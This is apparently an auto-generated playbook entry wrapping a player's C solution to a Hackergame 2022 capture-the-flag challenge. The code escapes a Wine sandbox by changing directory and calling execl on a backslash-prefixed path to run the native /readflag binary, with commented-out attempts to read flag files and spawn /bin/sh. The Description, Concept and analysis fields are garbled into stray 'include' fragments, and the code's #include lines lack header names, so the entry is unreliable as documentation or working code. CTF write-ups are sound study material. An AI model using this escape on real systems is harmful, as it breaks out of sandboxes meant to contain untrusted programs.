# execl

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C7CD4EA12DAE875A`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/Testla/14-杯窗鹅影/execl.c
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Testla/14-杯窗鹅影/execl.c
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

include "error_functions.h" include  include

## Concept

include "error_functions.h" include  include

## Objective

Use the documented execl script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- execl
- miscellaneous

## Tools

file

## Phases

### analysis: Review the documented script

include "error_functions.h" include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: execl

Run the documented execl script with challenge-specific values.

```c
#include "error_functions.h"

// #include 
#include 
#include 

void printcwd() {
    char wd[4096];
    if (getcwd(wd, sizeof(wd)) == NULL) {
        errExit("getcwd");
    }
    puts(wd);
}

int main(int argc, char *argv[]) {
    // const char *path = (argc == 1) ? "/readflag" : argv[1];
    // const char *path = "/readflag";

    // for (int i = 0; i < argc; ++i) {
    //     puts(argv[i]);
    // }
    // \\?\unix\dev\shm\a.exe

    // FILE *f;
    // f = fopen("/readflag", "r");
    // if (f == NULL) {
    //     perror("fopen /readflag");
    //     // No error printed
    // }
    // int c;
    // while ((c = fgetc(f)) != EOF) {
    //     printf("%02X", c);
    // }
    // puts("\ndone");
    // f = fopen("/flag2", "r");
    // if (f == NULL) {
    //     perror("fopen /flag2");
    // }
    // fopen /flag2: Permission denied

    // https://faq.cprogramming.com/cgi-bin/smartfaq.cgi?answer=1044654269&id=1043284392
    // https://learn.microsoft.com/en-us/cpp/c-runtime-library/reference/spawnlp?view=msvc-170
    // https://learn.microsoft.com/en-us/cpp/c-runtime-library/reference/spawnlp-wspawnlp?view=msvc-170
    // puts("Going to spawn");
    // _spawnlp(P_OVERLAY, path, path, NULL);
    // puts("Still running?");
    // perror("spawn failed");
    // spawn failed: No such file or directory

    // execlp(path, path, (char *)NULL);
    // errExit("execlp");
    // ERROR [ENOENT No such file or directory] execlp
    // man execve doesn't contain ENOENT
    // puts("Still running?");

    puts("Before chdir");
    printcwd();
    // On local computer
    // Z:\tmp\wine
    // On judge
    // unix
    if (chdir("/") == -1) {
        errExit("chdir");
    }
    puts("After chdir");
    printcwd();
    // On local computer
    // Z:\
    // On judge
    // unix

    // FILE *f;
    // f = fopen("readflag", "r");
    // if (f == NULL) {
    //     perror("fopen readflag");
    //     // No error printed
    // }
    // int c;
    // while ((c = fgetc(f)) != EOF) {
    //     printf("%02X", c);
    // }
    // puts("\ndone");
    // execl(&path[1], &path[1], (char *)NULL);
    // errExit("execl");
    // ERROR [ENOENT No such file or directory] execl
    // puts("Going to spawn");
    // _spawnlp(P_OVERLAY, &path[1], &path[1], NULL);
    // spawn failed: No such file or directory
    // perror("spawn failed");
    // puts("Still running?");
    // execl("/bin/sh", "sh", "-c", "date", (char *)NULL);
    // errExit("execl");
    // const char path[] = "./readflag";
    // const char path[] = "/readflag";
    // const char path[] = "\\readflag";
    const char path[] = "\\\\readflag";
    execl(path, path, (char *)NULL);
    errExit("execl");
    // return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/Testla/14-杯窗鹅影/execl.c`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Testla/14-杯窗鹅影/execl.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
